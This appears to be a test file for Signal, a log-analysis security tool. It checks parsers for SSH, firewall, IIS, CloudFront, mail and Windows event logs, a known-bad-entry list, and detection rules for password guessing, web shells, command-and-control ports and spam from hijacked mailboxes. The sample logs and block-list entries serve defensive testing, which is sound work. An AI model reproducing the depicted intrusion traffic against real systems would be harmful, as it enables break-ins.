  assert.deepEqual([l.hashes.size, l.nets.map(n => n.value), l.size, l.skipped], [1, ['198.51.100.0/24'], 11, 0]);
  const none = readBadList('Block these addresses today\n999.1.1.1\n0.0.0.0/0\ninvoice.exe\nip,first seen');
  assert.deepEqual([none.size, none.skipped], [0, 5], 'words, bad numbers, the whole internet and file names are not entries');
});

test('a known-bad entry matches only itself and the names under it', () => {
  const l = readBadList('1.2.3.4\nevil.example\n108.0.0.0\n198.51.100.0/24\n2001:db8::9'), hit = t => [...onBadList(t, l)];
  assert.deepEqual(hit('from 1.2.3.4 port 22'), ['1.2.3.4']); assert.deepEqual(hit('http://1.2.3.4/x'), ['1.2.3.4']); assert.deepEqual(hit('GET cdn.Evil.example/'), ['evil.example']);
  assert.deepEqual(hit('198.51.100.77'), ['198.51.100.0/24']); assert.deepEqual(hit('from 2001:db8:0:0:0:0:0:9 port 1'), ['2001:db8::9']);
  for (const quiet of ['11.2.3.4', '1.2.3.40', '1.2.3.4.5', 'notevil.example', 'evil.example.org', 'Chrome/108.0.0.0 Safari', '198.51.101.7']) assert.deepEqual(hit(quiet), [], quiet);
});

test('a listed address: contact counts most, blocked or knocking counts less, no list means no finding', () => {
  const run = (text, list) => { const p = parseLogs(text), badList = readBadList(list), findings = runRules(p.events, { ...DEFAULTS, badList }, {}, []);
    return { ...p, findings, listed: badList.size, storylines: buildStorylines(findings, p.events, DEFAULTS) }; };
  const ssh = (what, ip) => `2026-11-30T09:00:00Z web-01 sshd[1]: ${what} for sam from ${ip} port 40000 ssh2`, fw = what => `2026-11-30T09:01:00+00:00 fw-01 kernel: [UFW ${what}] IN= OUT=eth0 SRC=10.20.0.5 DST=203.0.113.9 PROTO=TCP SPT=52000 DPT=443`;
  const found = (text, list = '203.0.113.9') => run(text, list).findings.filter(f => f.rule.id === 'on-list').map(f => [f.key, f.severity, f.rule.attack.id]);
  assert.deepEqual(found(fw('ALLOW')), [['203.0.113.9', 3, 'T1071']]); assert.deepEqual(found(fw('BLOCK')), [['203.0.113.9', 2, 'T1071']]);
  assert.deepEqual(found(ssh('Accepted publickey', '203.0.113.9')), [['203.0.113.9', 3, 'T1595']]); assert.deepEqual(found(ssh('Failed password', '203.0.113.9')), [['203.0.113.9', 2, 'T1595']]);
  assert.deepEqual(found(fw('ALLOW'), ''), []); assert.deepEqual(found(fw('ALLOW'), '203.0.113.90'), []);
  const hit = shortAnswer(run(fw('ALLOW'), '203.0.113.9\nevil.example')); assert.equal(hit.title, 'Something on your list is in these logs'); assert.match(hit.text, /1 of the 2 entries on your list is in/);
  assert.match(shortAnswer(run(fw('ALLOW'), 'evil.example')).text, /The entry on your list isn't in the lines Signal read/);
  const s = SCENARIOS.find(x => x.id === 'breach'), listed = run(s.text, '203.0.113.42'), plain = run(s.text, '');
  assert.deepEqual(listed.storylines.map(x => [x.src, x.findings.length]), plain.storylines.map(x => [x.src, x.findings.length]), 'a list never changes the story'); assert.equal(shortAnswer(listed).title, shortAnswer(plain).title);
});


test('list coverage uses exact finding keys and distinct proof, including benign review and disabled checks', () => {
  const list = readBadList('203.0.113.42\n198.51.100.0/24\ncdn.example\nD41D8CD98F00B204E9800998ECF8427E\nnot a list entry');
  const f = (key, n, id = 'on-list') => ({ key, rule: { id }, id: id + ':' + key, evidence: n.map(x => ({ n: x })) });
  const findings = [f('cdn.example', [2, 2, 3]), f('203.0.113.42', [1]), f('198.51.100.0/24', [4], 'other-rule'), f('unlisted.example', [5])];
  const result = badListCoverage(list, findings, true);
  assert.equal(list.skipped, 1);
  assert.equal(result.matched, 2);
  assert.equal(result.checked, true);
  assert.deepEqual(result.rows.map(r => [r.value, r.lines, r.finding]), [
    ['203.0.113.42', 1, 'on-list:203.0.113.42'], ['cdn.example', 2, 'on-list:cdn.example'],
    ['198.51.100.0/24', 0, null], ['d41d8cd98f00b204e9800998ecf8427e', 0, null]
  ]);
  const off = badListCoverage(list, findings, false);
  assert.equal(off.checked, false);
  assert.equal(off.matched, 0);
  assert.ok(off.rows.every(r => !r.finding && !r.lines));
  assert.deepEqual(badListCoverage(readBadList('not a list entry'), findings, false).rows, []);
  assert.deepEqual(filterBadListCoverage(result, ' CDN.EXAMPLE ').map(r => r.value), ['cdn.example']);
  assert.deepEqual(filterBadListCoverage(result, '', true).map(r => r.value), ['203.0.113.42', 'cdn.example']);
  assert.deepEqual(filterBadListCoverage(result, '198.51', true), []);
  assert.deepEqual(filterBadListCoverage(result, '198.51').map(r => r.value), ['198.51.100.0/24']);
  assert.deepEqual(filterBadListCoverage(off, 'cdn').map(r => r.value), ['cdn.example']);
  assert.deepEqual(filterBadListCoverage(off, '', true), []);
  assert.equal(result.matched, 2, 'view filters do not alter recorded totals');
});

test('IIS logs: columns come from the #Fields line, in any order, and headings are not log lines', () => {
  const usual = '2026-12-24 21:35:44 10.0.0.12 GET /a.aspx id=7 443 SHOP\\lena 203.0.113.88 Mozilla/5.0+(Windows+NT+10.0) - 404 0 2 16';
  const { events: [a], lines, unparsed } = parseLogs(`#Software: Microsoft Internet Information Services 10.0\n#Date: 2026-12-24 21:00:03\n#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status sc-bytes s-computername\n2026-12-24 21:35:44 203.0.113.88 POST /up.aspx - 200 512 WEB01\n#Note: not a heading`);
  assert.deepEqual([a.src, a.host, a.outcome, a.time.clock, a.fields.path, a.fields.status, a.fields.bytes], ['203.0.113.88', 'WEB01', 'success', 'abs', '/up.aspx', 200, 512]);
  assert.deepEqual([lines.map(l => l.n), unparsed.map(l => l.n)], [[4, 5], [5]]);
  // Pasted without its heading.
  const [b] = parseLogs(usual).events;
  assert.deepEqual([b.src, b.user, b.outcome, b.fields.path, b.fields.agent, b.host], ['203.0.113.88', 'lena', 'failure', '/a.aspx?id=7', 'Mozilla/5.0 (Windows NT 10.0)', undefined]);
  // A row that doesn't fit, or another kind of line that starts the same way, isn't guessed at.
  for (const bad of [usual.replace(' 404 ', ' - '), usual + ' extra', usual.replace('203.0.113.88', 'someone'), usual.replace('2026-12-24', '2026-13-44')]) assert.equal(parseLogs(bad).events.length, 0, bad);
  assert.equal(parseLogs(`#Fields: date time c-ip cs-method cs-uri-stem sc-status\n2026-12-24 21:35:44 web-01 sshd[1]: Failed password for root from 203.0.113.9 port 4000 ssh2`).events[0].parser, 'sshd');
});

test('Windows Firewall and CloudFront logs are read, each on its own clock', () => {
  const row = (action, src, dst, port, path, end = '') => `2026-12-24 21:35:44 ${action} TCP ${src} ${dst} 50122 ${port} 0 - 0 0 0 - - - ${path}${end}`;
  const { events: [drop, out, info] , unparsed } = parseLogs([row('DROP', '203.0.113.88', '10.0.0.12', 3389, 'RECEIVE'), row('ALLOW', '10.0.0.12', '198.51.100.7', 4444, 'SEND', ' 1234'), row('INFO-EVENTS-LOST', '-', '-', '-', '-')].join('\n'));
  assert.deepEqual([drop.type, drop.src, drop.fields.dst, drop.fields.dport, drop.fields.inbound, drop.time.clock], ['Firewall deny', '203.0.113.88', '10.0.0.12', 3389, true, 'local']);
  assert.equal(info, undefined); assert.equal(unparsed.length, 1);
  assert.deepEqual(runRules([drop, out], DEFAULTS).filter(f => f.rule.id === 'c2-port').map(f => f.key), ['10.0.0.12']);
  assert.ok(!runRules(parseLogs(row('ALLOW', '203.0.113.88', '10.0.0.12', 4444, 'RECEIVE')).events, DEFAULTS).some(f => f.rule.id === 'c2-port'), 'a connection coming in is not one going out');
  const [cf] = parseLogs('#Version: 1.0\n#Fields: date time x-edge-location sc-bytes c-ip cs-method cs(Host) cs-uri-stem sc-status cs(Referer) cs(User-Agent) cs-uri-query\n' + ['2026-12-24', '21:35:44', 'SEA19-C1', '2390', '203.0.113.88', 'GET', 'd111111abcdef8.cloudfront.net', '/index.html', '200', '-', 'curl/8.5.0%20(test)', 'a=1'].join('\t')).events;
  assert.deepEqual([cf.src, cf.fields.path, cf.fields.bytes, cf.fields.agent, cf.time.clock], ['203.0.113.88', '/index.html?a=1', 2390, 'curl/8.5.0 (test)', 'abs']);
});

test('the poster that ran commands: the attacker is found, the customer is not', () => {
  const c = caseOf('poster');
  assert.deepEqual(c.findings.map(f => f.rule.id).sort(), ['web-exploit', 'web-scan', 'web-shell']);
  assert.ok(c.findings.every(f => f.key === '203.0.113.88'));
  assert.match(c.findings.find(f => f.rule.id === 'web-shell').summary, /ipconfig/);
  // The shop still needs its upload page.
  const remove = responsePlan(c.storylines[0]).flatMap(p => p.steps || p).map(x => x.text).find(t => /If an unauthorized web shell is confirmed/.test(t));
  assert.match(remove, /poster\.aspx/); assert.doesNotMatch(remove, /\/upload\.aspx/);
  assert.deepEqual(commandsFor('block', '203.0.113.88', c.findings[0].evidence).map(x => x.system), ['Windows PowerShell']);
});


test('web response pivots preserve actual IIS codes and CloudFront results without inventing missing fields', () => {
  const lines = [
    '#Fields: date time c-ip cs-method cs-uri-stem sc-status sc-substatus sc-win32-status',
    '2026-12-24 21:35:44 203.0.113.88 GET /test 404 3 5',
    '2026-12-24 21:35:45 203.0.113.88 GET /test 404 0 0',
    '2026-12-24 21:35:46 203.0.113.88 GET /test 404 - -',
    '2026-12-24 21:35:47 203.0.113.88 GET /test 404 unknown nope',
    '#Fields: date time c-ip cs-method cs-uri-stem sc-status x-edge-location x-edge-result-type x-edge-response-result-type x-edge-detailed-result-type',
    '2026-12-24 21:36:01 203.0.113.88 GET /test 200 SEA19-C1 Hit Hit Hit',
    '2026-12-24 21:36:02 203.0.113.88 GET /test 000 SEA19-C1 Error Miss ClientCommError',
    '2026-12-24 21:36:03 198.51.100.23 GET /test 200 SEA19-C1 Hit Hit Hit',
    '#Fields: date time c-ip cs-method cs-uri-stem sc-status x-edge-result-type',
    '2026-12-24 21:36:04 203.0.113.88 GET /test 200 Miss',
    '203.0.113.88 - - [24/Dec/2026:21:35:44 +0000] "GET /test HTTP/1.1" 404 42 "-" "TrainingAgent"'
  ];
  const events = parseLogs(lines.join('\n')).events;
  const e = n => events.find(x => x.n === n), match = q => events.filter(compile(q)).map(x => x.n);
  assert.equal(events.length, 9);
  assert.deepEqual([e(2).fields.substatus, e(2).fields.winstatus], [3, 5]);
  assert.deepEqual([e(3).fields.substatus, e(3).fields.winstatus], [0, 0]);
  assert.deepEqual([e(4).fields.substatus, e(5).fields.winstatus], [undefined, undefined]);
  assert.equal(e(8).outcome, null, '000 does not prove an HTTP response succeeded');
  assert.equal(e(11).fields.service, 'cloudfront', 'recorded edge result identifies CloudFront without a location');
  assert.deepEqual(match('status:=404 substatus:=0 winstatus:=0'), [3]);
  assert.deepEqual(match('substatus:>=0'), [2, 3]);
  assert.deepEqual(match('edgelocation:=SEA19-C1 edgeresult:=Hit'), [7, 9]);
  assert.deepEqual(match('edgeresponse:=Miss edgedetail:=ClientCommError'), [8]);
  assert.deepEqual(match('edgeresult:=Miss'), [11]);
  assert.equal(eventFieldFilter(e(3), 'substatus', 0), 'substatus:0');
  assert.equal(eventFieldFilter(e(4), 'winstatus', 0), null);
  assert.equal(eventFieldFilter(e(8), 'edgeDetail', 'ClientCommError'), 'edgedetail:ClientCommError');
  assert.equal(eventFieldFilter(e(11), 'edgeLocation', 'SEA19-C1'), null);
  assert.equal(eventFieldFilter(e(12), 'substatus', 0), null);
  assert.deepEqual(match(narrowEventQuery('src:=203.0.113.88', eventFieldFilter(e(7), 'edgeResult', 'Hit'))), [7]);
});

const mailLine = (says, part = 'postfix/smtpd[21]', at = '10:00:00') => `Dec 23 ${at} mail ${part}: ${says}`;
const queued = (id, user, src, people, at) => [mailLine(`${id}: client=unknown[${src}], sasl_method=LOGIN, sasl_username=${user}`, 'postfix/submission/smtpd[21]', at), mailLine(`${id}: from=<${user}>, size=900, nrcpt=${people} (queue active)`, 'postfix/qmgr[9]', at)];
test('Postfix and Dovecot: logins, emails sent and emails refused are read, and the rest is listed', () => {
  const r = analyze([
    mailLine('connect from unknown[203.0.113.7]'),
    mailLine('warning: unknown[203.0.113.7]: SASL LOGIN authentication failed: authentication failure'),
    mailLine('warning: unknown[2001:db8::7]: SASL PLAIN authentication failed: (reason unavailable), sasl_username=ana@shop.example'),
    ...queued('4F2A91C0', 'ana', '192.0.2.5', 3),
    mailLine('4F2A91C0: from=<ana>, size=900, nrcpt=2 (queue active)', 'postfix/qmgr[9]'),
    mailLine('4F2A91C0: to=<x@gone.example>, relay=none, delay=1, dsn=5.1.1, status=bounced (unknown user)', 'postfix/smtp[5]'),
    mailLine('77AA00BB: client=mx.other.example[198.51.100.9]'), mailLine('77AA00BB: from=<them@other.example>, size=900, nrcpt=1 (queue active)', 'postfix/qmgr[9]'),
    mailLine('imap-login: Login: user=<ana>, method=PLAIN, rip=192.0.2.5, lip=10.0.0.2, mpid=7, TLS', 'dovecot'),
    mailLine('imap-login: Disconnected: Connection closed (auth failed, 1 attempts in 2 secs): user=<bo>, method=PLAIN, rip=203.0.113.7, lip=10.0.0.2', 'dovecot'),
    'Dec 23 10:00:00 imap-login: Info: Logged in: user=<ana>, method=PLAIN, rip=192.0.2.5, lip=10.0.0.2, mpid=7',
    mailLine('imap(ana)<7><x>: Disconnected: Logged out in=5 out=9', 'dovecot')].join('\n'));
  assert.deepEqual(r.unparsed, []); assert.ok(r.events.every(e => e.parser === 'mail'));
  assert.deepEqual(r.events.map(e => e.type), ['Routine message', 'Failed login', 'Failed login', 'Successful login', 'Email sent', 'Routine message', 'Email refused', 'Routine message', 'Routine message', 'Successful login', 'Failed login', 'Successful login', 'Routine message']);
  assert.deepEqual(r.events.slice(1, 5).map(e => [e.user, e.src]), [[undefined, '203.0.113.7'], ['ana@shop.example', '2001:db8::7'], ['ana', '192.0.2.5'], ['ana', '192.0.2.5']]);
  assert.equal(r.events[4].fields.recipients, 3, 'a retry is not a second email');
});

test('mail logs: made-up names and other programs cannot fake a login', () => {
  const [e] = parseLogs(mailLine('imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<x>, method=PLAIN, rip=192.0.2.5, lip=1.1.1.1, >, method=PLAIN, rip=203.0.113.7, lip=10.0.0.2', 'dovecot')).events;
  assert.equal(e.src, '203.0.113.7'); assert.equal(e.type, 'Failed login');
  assert.deepEqual(parseLogs('Dec 23 10:00:00 web app[3]: dovecot: imap-login: Login: user=<ana>, method=PLAIN, rip=192.0.2.5, lip=10.0.0.2').events.filter(x => x.parser === 'mail'), []);
});

test('bulk email: 200 recipient deliveries within an hour from one account, and a newsletter-sized email is left alone', () => {
  const blast = lines => analyze(lines.flat().join('\n')).findings.filter(f => f.rule.id === 'mail-blast');
  assert.deepEqual(blast([queued('AAAA1', 'ana', '192.0.2.5', 199)]), []);
  assert.deepEqual(blast([queued('AAAA1', 'ana', '192.0.2.5', 150, '10:00:00'), queued('AAAA2', 'ana', '192.0.2.5', 150, '11:30:00')]), [], 'spread out');
  assert.deepEqual(blast([queued('AAAA1', 'ana', '192.0.2.5', 150), queued('AAAA2', 'bo', '192.0.2.6', 150)]), [], 'two people');
  const [f] = blast([queued('AAAA1', 'ana', '192.0.2.5', 50, '08:00:00'), queued('AAAA2', 'ana', '192.0.2.5', 150, '10:00:00'), queued('AAAA3', 'ana', '192.0.2.5', 150, '10:20:00')]);
  assert.equal(f.title, 'ana queued 300 email deliveries'); assert.deepEqual(f.evidence.map(e => e.n), [3,4,5,6], 'only that hour and its exact authenticated submission proof'); assert.equal(f.confidence, 'medium');
  const alone = analyze(queued('AAAA1', 'ana', '192.0.2.5', 400).join('\n')); assert.equal(shortAnswer(alone).title, 'A mailbox may be sending spam');
});

test('invoices nobody sent: the stolen mailbox, and Tom is left alone', () => {
  const c = caseOf('mailbox'), [story] = c.storylines, plan = responsePlan(story);
  assert.deepEqual(c.unparsed, []); assert.equal(c.storylines.length, 1); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  assert.ok(!c.findings.some(f => f.key.startsWith('tom@'))); assert.match(c.findings.find(f => f.rule.id === 'mail-blast').title, /^lena@.* queued 600 email deliveries$/);
  assert.ok(plan.some(p => p.commands.some(x => x.text === 'sudo postsuper -h ALL')));
  assert.ok(!plan.some(p => /rebuild/.test(p.text)), 'sending email is no reason to rebuild the server');
});

test('password guessing where the log leaves out the account says so', () => {
  const r = analyze(Array.from({ length: 4 }, () => mailLine('warning: unknown[203.0.113.7]: SASL LOGIN authentication failed: UGFzc3dvcmQ6')).join('\n'));
  assert.match(r.findings.find(f => f.rule.id === 'brute-force').summary, /^4 failed logins in 0s\. The log doesn't name the account\.$/);
});


test('redaction protects Postfix recipients, envelope senders, raw and unread email addresses', () => {
  const logs = [
    'Dec 23 10:00:00 mailhost postfix/submission/smtpd[21]: AAAA1: client=unknown[192.0.2.5], sasl_method=LOGIN, sasl_username=ana@shop.example',
    'Dec 23 10:00:01 mailhost postfix/qmgr[9]: AAAA1: from=<billing+notice@shop.example>, size=900, nrcpt=3 (queue active)',
    'Dec 23 10:00:02 mailhost postfix/smtp[5]: AAAA1: to=<victim+tag@other.example>, relay=none, delay=1, dsn=5.1.1, status=bounced (unknown user)',
    'Dec 23 10:00:03 mailhost postfix/smtp[5]: AAAA1: to=<quiet@internal>, relay=mx.example, delay=1, dsn=2.0.0, status=sent (accepted)',
    'unrecognized: unread+tag@private.example and "quoted name"@other.example',
    'unrecognized: user@[192.0.2.44] from=<billing=tag/segment@shop.example>'
  ].join('\n');
  const { events, lines } = parseLogs(logs);
  const redact = makeRedactor(events, lines);
  const result = redact(logs);
  assert.doesNotMatch(result, /(?:ana|billing\+notice|victim\+tag|quiet|unread\+tag|"quoted name"|user)@/);
  assert.match(result, /sasl_username=user-\d+/);
  assert.match(result, /from=<user-\d+>/);
  assert.doesNotMatch(result, /billing=tag/);
  assert.match(result, /to=<user-\d+>/);
  const values = ['ana@shop.example','billing+notice@shop.example','victim+tag@other.example','quiet@internal','unread+tag@private.example','"quoted name"@other.example','user@[192.0.2.44]','billing=tag/segment@shop.example'];
  for (const value of values) {
    const alias = redact(value);
    assert.match(alias, /^user-\d+$/);
    assert.ok(result.includes(alias));
    assert.equal(redact(value), alias);
    assert.equal(redact.reverse(alias), value);
  }
  assert.equal(new Set(values.map(redact)).size, values.length);
  assert.doesNotMatch(redact('A later analyst note names extra@shop.example and 203.0.113.99.'), /extra@|203\.0\.113\.99/);
  const collision = makeRedactor([{ user: 'user-1' }, { user: 'ana' }, { host: 'shop.example' }], []);
  const full = collision('ana@shop.example');
  assert.match(full, /^user-\d+$/);
  assert.equal(collision.reverse(full), 'ana@shop.example');
  assert.equal(collision('ana@shop.example'), full);
});

const evtxEvent = (id, sec, data, more) => ({ id, time: `2026-12-21T15:00:${String(sec).padStart(2, '0')}.123Z`, data, ...more });
const evtxBreakIn = [
  [...[3, 4, 5, 6].map(s => evtxEvent(4625, s, { TargetUserName: 'pat', LogonType: 10, Status: { hex: 0xc000006d }, IpAddress: '203.0.113.50', WorkstationName: null })),
    evtxEvent(4624, 9, { TargetUserName: 'pat', LogonType: 10, IpAddress: '203.0.113.50' })],
  [evtxEvent(4720, 20, { TargetUserName: 'helper', SubjectUserName: 'pat' }), evtxEvent(4732, 21, { MemberName: '-', MemberSid: { sid: 'S-1-5-21-7-8-9-1001' }, TargetUserName: 'Administrators', SubjectUserName: 'pat' }),
    evtxEvent(1102, 30, { SubjectUserName: 'pat' }, { log: 'LogFileCleared' })]];

test('a Windows .evtx file opens as it is, and says the same as its XML', () => {
  const file = new Uint8Array(evtxFile(evtxBreakIn)), { events, damaged } = readEvtx(file);
  assert.equal(damaged, 0); assert.equal(events.length, 8);
  assert.match(events[1], /<EventID[^>]*>4625<\/EventID>.*SystemTime="2026-12-21T15:00:04\.123Z".*<Data Name="Status">0xc000006d<\/Data><Data Name="IpAddress">203\.0\.113\.50</);
  assert.match(events[6], /S-1-5-21-7-8-9-1001/);
  const opened = decodeFile(file.buffer);
  assert.equal(opened.note, 'Read 8 Windows events.'); assert.equal(opened.text, prepare(events.join('\n')).text);
  const r = analyze(opened.text); assert.equal(r.events.length, 8);
  for (const id of ['success-after-fail', 'account-change', 'log-cleared']) assert.ok(ids(r).includes(id), id);
});

test('.evtx events come out in order after the log starts again from the top', () => {
  const one = s => [evtxEvent(4625, s, { TargetUserName: `u${s}` })];
  const { events } = readEvtx(new Uint8Array(evtxFile([one(3), one(1), one(2)], [9, 7, 8])));
  assert.deepEqual(events.map(e => e.match(/>(u\d)</)[1]), ['u1', 'u2', 'u3']);
});

test('text inside a .evtx event can never become another event', () => {
  const fake = `x" IpAddress="10.0.0.1"</Data></EventData></Event>\n${winEvent(1102, 1, {})}`;
  const opened = decodeFile(new Uint8Array(evtxFile([[evtxEvent(4625, 1, { TargetUserName: fake, IpAddress: '203.0.113.9' })]])).buffer);
  assert.equal(opened.text.split('\n').length, 1); const { events } = parseLogs(opened.text);
  assert.equal(events.length, 1); assert.equal(events[0].src, '203.0.113.9');
});

test('a damaged .evtx file keeps what it can, says what it left out, and never hangs', () => {
  const good = evtxFile(evtxBreakIn), broken = Uint8Array.from(good), second = 4096 + 65536;
  broken.fill(0xff, second + 512 + 24, second + 512 + 60);
  const r = readEvtx(broken); assert.equal(r.damaged >= 1, true); assert.ok(r.events.length >= 5 && r.events.length < 8);
  assert.match(decodeFile(broken.buffer).note, /^Read \d Windows events\. At least \d more (was|were) damaged and left out\.$/);
  assert.equal(readEvtx(Uint8Array.from(good.subarray(0, second + 700))).events.length, 5, 'a file cut short keeps its whole chunks');
  assert.match(decodeFile(new Uint8Array(evtxFile([])).buffer).problem, /no events/);
  let seed = 7; const random = n => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) % n;
  for (let i = 0; i < 400; i++) {
    const noisy = Uint8Array.from(good); for (let j = 0; j < 12; j++) noisy[4096 + 65536 * random(2) + 512 + random(4000)] = random(256);
    const out = readEvtx(noisy); assert.ok(out.events.length <= 8 && out.events.every(e => typeof e === 'string'));
  }
});


test('mail bulk evidence links only the exact submitted queue instance, not matching text on another server or reuse', () => {
  const line = (host, at, part, text) => `Dec 23 ${at} ${host} postfix/${part}[21]: ${text}`;
  const login = (host, id, at) => line(host, at, 'smtpd', `${id}: client=unknown[192.0.2.5], sasl_method=LOGIN, sasl_username=ana@shop.example`);
  const queue = (host, id, n, at) => line(host, at, 'qmgr', `${id}: from=<invoice@shop.example>, size=900, nrcpt=${n} (queue active)`);
  const bounced = (host, id, at, who = 'test') => line(host, at, 'smtp', `${id}: to=<${who}@other.example>, relay=none, delay=1, dsn=5.1.1, status=bounced (unknown user)`);
  const id = 'ABCDE1';
  const lines = [
    login('mail-a', id, '10:00:00'), queue('mail-a', id, 250, '10:00:01'), bounced('mail-a', id, '10:00:02'),
    bounced('mail-a', id, '10:00:03'), // duplicate recipient refusal
    line('mail-a', '10:00:04', 'qmgr', `${id}: removed`),
    bounced('mail-a', id, '10:00:05'), // no longer tracked
    login('mail-b', id, '12:00:00'), queue('mail-b', id, 1, '12:00:01'),
    ...Array.from({ length: 5 }, (_, i) => bounced('mail-b', id, '12:00:02', 'other' + i)),
    login('mail-a', id, '13:00:00'), queue('mail-a', id, 1, '13:00:01'), bounced('mail-a', id, '13:00:02')
  ];
  const result = analyze(lines.join('\n')), f = result.findings.find(f => f.rule.id === 'mail-blast'), e = n => result.events.find(x => x.n === n);
  assert.equal(f.title, 'ana@shop.example queued 250 email deliveries');
  assert.equal(f.confidence, 'medium', 'unrelated and duplicate refusal rows cannot inflate confidence');
  assert.deepEqual(f.evidence.map(x => x.n), [1, 2, 3]);
  assert.equal(e(6).type, 'Routine message');
  assert.deepEqual(result.events.filter(compile('mailsubmission:=1')).map(x => x.n), [1,2,3,4]);
  assert.equal(eventFieldFilter(e(2), 'submission', 1), 'mailsubmission:1');
  assert.equal(eventFieldFilter(e(2), 'queue', id), 'mailqueue:' + id);
  assert.deepEqual(result.events.filter(compile(narrowEventQuery('host:=mail-b', 'mailqueue:' + id))).map(x => x.n), [7,8,9,10,11,12,13]);
  const real = analyze([login('mail-a', id, '10:00:00'), queue('mail-a', id, 250, '10:00:01'), ...Array.from({length:5},(_,i)=>bounced('mail-a',id,'10:00:02','distinct'+i))].join('\n'));
  assert.equal(real.findings.find(x=>x.rule.id==='mail-blast').confidence,'high','distinct same-instance refusals still count');
});

test('mail proof does not cross clock groups, missing server context or reversed lifecycle', () => {
  const first = 'Dec 23 10:00:00 mail-a postfix/smtpd[1]: ABCDE2: client=unknown[192.0.2.5], sasl_method=LOGIN, sasl_username=ana@shop.example';
  const queue = 'mail-a postfix/qmgr[1]: ABCDE2: from=<invoice@shop.example>, size=900, nrcpt=250 (queue active)';
  for (const second of ['2026-12-23T10:00:01Z ' + queue, '2000-12-23 10:00:01 ' + queue, 'Dec 23 09:59:59 ' + queue, 'Dec 23 10:00:01 ' + queue.replace('mail-a ', '')]) {
    const r = analyze([first, second].join('\n'));
    assert.deepEqual(r.events.map(e=>e.type), ['Successful login','Routine message']);
    assert.ok(!r.findings.some(f=>f.rule.id==='mail-blast'));
  }
  const a = [first, 'Dec 23 10:00:01 ' + queue.replace('250','100')];
  const b = a.map(s=>s.replace(/^Dec 23 (\d\d:\d\d:\d\d)/, '2000-12-23 $1').replace('ABCDE2','ABCDE3'));
  const mixed = analyze([...a,...b].join('\n'));
  assert.equal(mixed.events.filter(e=>e.type==='Email sent').length,2);
  assert.ok(!mixed.findings.some(f=>f.rule.id==='mail-blast'),'yearless and dated local are not combined');
  const c = a.map(s=>s.replace('mail-a','mail-b').replace('ABCDE2','ABCDE4'));
  const separate = analyze([...a,...c].join('\n'));
  assert.equal(separate.events.filter(e=>e.type==='Email sent').length,2);
  assert.ok(!separate.findings.some(f=>f.rule.id==='mail-blast'),'unproven same account labels on different servers are not combined');
  const reversed = analyze([first, first.replace('10:00:00','09:00:00'), 'Dec 23 10:00:01 ' + queue].join('\n'));
  assert.deepEqual(reversed.events.map(e=>e.type),['Successful login','Successful login','Routine message']);
  assert.ok(!reversed.findings.some(f=>f.rule.id==='mail-blast'),'out-of-order reused ID is ambiguous');

});

// sw.js in a stand-in browser: `online` is the network, and `cache` is what it saved.
async function offlineWorker(site) {
  const { runInNewContext } = await import('node:vm'), at = 'https://signal.test/app/', cache = new Map(), on = {}, net = { online: true, site };
  const fetch = async request => {
    const url = request.url ?? request, name = url.slice(at.length);
    if (!net.online) throw new TypeError('offline');
    return new Response(net.site[name] ?? 'missing', { status: name in net.site ? 200 : 404 });
  };
  const store = {
    keys: async () => [...cache.keys()].map(url => ({ url })), delete: async url => cache.delete(url),
    match: async url => cache.get(url)?.clone(), put: async (url, page) => { cache.set(url, page); },
    addAll: async urls => {
      const got = await Promise.all(urls.map(fetch));
      if (got.some(page => !page.ok)) throw new TypeError('missing file');
      urls.forEach((url, i) => cache.set(url, got[i]));
    },
  };
  runInNewContext(readFileSync(new URL('../sw.js', import.meta.url), 'utf8'), {
    self: { location: at + 'sw.js', addEventListener: (name, run) => { on[name] = run; }, skipWaiting() {}, clients: { claim() {} } },
    caches: { open: async () => store }, fetch, URL, Response, Set, Promise,
  });
  const send = async (name, request) => {
    const waits = []; let answer;
    on[name]({ request, waitUntil: work => waits.push(work), respondWith: page => { answer = page; } });
    const page = await answer; await Promise.all(waits);
    return page && (page.type === 'error' ? 'error' : page.text());
  };
  const get = (name, extra) => send('fetch', { method: 'GET', mode: 'no-cors', url: new URL(name, at).href, ...extra });
  return { net, cache, get, install: () => send('install'), open: (name = '') => get(name, { mode: 'navigate' }), names: () => [...cache.keys()].map(url => url.slice(at.length)).sort() };
}

test('after one visit Signal opens offline, with every script it loads', async () => {
  const html = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const files = ['css/app.css', ...readdirSync(new URL('../js/', import.meta.url)).map(name => 'js/' + name)];
  const version = html.match(/app\.css(\?v=\d+)/)[1], site = { '': html, ...Object.fromEntries(files.map(name => [name + version, name])) };
  const worker = await offlineWorker(site); await worker.install();
  assert.deepEqual(worker.names(), Object.keys(site).sort());
  worker.net.online = false;
  assert.equal(await worker.open(), html); assert.equal(await worker.open('?from=link'), html); assert.equal(await worker.open('index.html'), html);
  for (const name of files) assert.equal(await worker.get(name + version), name);
});

test('a new version of Signal is used at once, and a broken download keeps the old copy', async () => {
  const v1 = { '': 'js/app.js?v=1', 'js/app.js?v=1': 'one' }, v2 = { '': 'js/app.js?v=2', 'js/app.js?v=2': 'two' };
  const worker = await offlineWorker(v1); await worker.install();
  worker.net.site = { '': v2[''] }; assert.equal(await worker.open(), v2['']); // the script isn't there yet
  worker.net.online = false; assert.equal(await worker.open(), v1['']); assert.equal(await worker.get('js/app.js?v=1'), 'one');
  worker.net.online = true; worker.net.site = v2; assert.equal(await worker.open(), v2['']);
  worker.net.online = false; assert.equal(await worker.open(), v2['']); assert.equal(await worker.get('js/app.js?v=2'), 'two');
  assert.deepEqual(worker.names(), Object.keys(v2).sort());
});

test('the offline copy never holds logs, other pages or other sites', async () => {
  const worker = await offlineWorker({ '': 'js/app.js?v=1', 'js/app.js?v=1': 'one', 'docs/screenshot.jpg': 'picture' }); await worker.install();
  const before = worker.names();
  for (const ask of [['api/scan', { method: 'POST' }], ['docs/screenshot.jpg'], ['docs/', { mode: 'navigate' }], ['https://other.test/js/app.js?v=1'], ['js/app.js']]) assert.equal(await worker.get(...ask), undefined);
  assert.deepEqual(worker.names(), before);
});

test('FortiGate IPS pivots use the recorded name and severity, without inventing IDS priorities', () => {
  const ips = (name, severity) => forti('utm', 'ips', `srcip=203.0.113.9 dstip=10.0.5.10 dstport=443 action="detected" attack="${name}" ${severity === undefined ? '' : `severity="${severity}"`}`);
  const events = parseLogs([
    ips('Training alert', 'critical'), ips('Training alert extra', 'critical'),
    ips('Training alert', 'medium'), ips('Training alert', undefined),
    eve('alert', { alert: { signature: 'Training alert', category: 'Test', severity: 1, action: 'allowed' } }),
